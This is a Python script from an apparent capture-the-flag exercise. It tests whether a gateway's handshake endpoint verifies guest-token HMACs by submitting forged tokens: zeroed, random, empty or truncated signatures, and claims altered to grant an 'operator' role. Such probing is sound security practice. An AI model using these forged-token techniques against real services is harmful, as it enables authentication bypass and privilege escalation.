#!/usr/bin/env python3
"""Test whether handshake really verifies the guest-token HMAC: typ=guest claims with bad sigs."""
import sys, json, base64, time, os
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def mkpub():
    priv = ec.generate_private_key(ec.SECP256R1())
    return base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
def hs(tok):
    return gw.http_post_json("/api/transport/handshake", {"guest_token": tok, "client_pub": mkpub()})

def main():
    st, hd, b = gw.http_post_json("/api/session", {})
    tok = json.loads(b)["guest_token"]
    P, S = tok.split(".")
    payload = base64.urlsafe_b64decode(P + "=" * (-len(P) % 4))
    sig = base64.urlsafe_b64decode(S + "=" * (-len(S) % 4))
    now = int(time.time())
    print("valid payload", payload, "siglen", len(sig), flush=True)
    time.sleep(0.6)
    cases = {
        "valid": tok,
        "valid_payload_zero_sig32": P + "." + b64u(b"\x00" * 32),
        "valid_payload_rand_sig32": P + "." + b64u(os.urandom(32)),
        "valid_payload_empty_sig": P + ".",
        "valid_payload_short_sig": P + "." + b64u(b"\x00" * 16),
        "guest_claims_zero_sig": b64u(json.dumps({"typ":"guest","sub":"guest-00000000","iat":now},separators=(",",":")).encode()) + "." + b64u(b"\x00"*32),
        "guest_role_operator_zero_sig": b64u(json.dumps({"typ":"guest","role":"operator","sub":"guest-00000000","iat":now},separators=(",",":")).encode()) + "." + b64u(b"\x00"*32),
        "operator_claims_zero_sig": b64u(json.dumps({"typ":"operator","sub":"operator","iat":now},separators=(",",":")).encode()) + "." + b64u(b"\x00"*32),
        "valid_payload_plus_role_orig_sig": b64u(payload[:-1] + b',"role":"operator"}') + "." + S,
        "valid_payload_plus_typ_orig_sig": b64u(payload.replace(b'"typ":"guest"', b'"typ":"operator"')) + "." + S,
    }
    for name, t in cases.items():
        st, hd, b = hs(t)
        print(name, "=>", st, b[:110], flush=True)
        time.sleep(0.8)

if __name__ == '__main__':
    main()
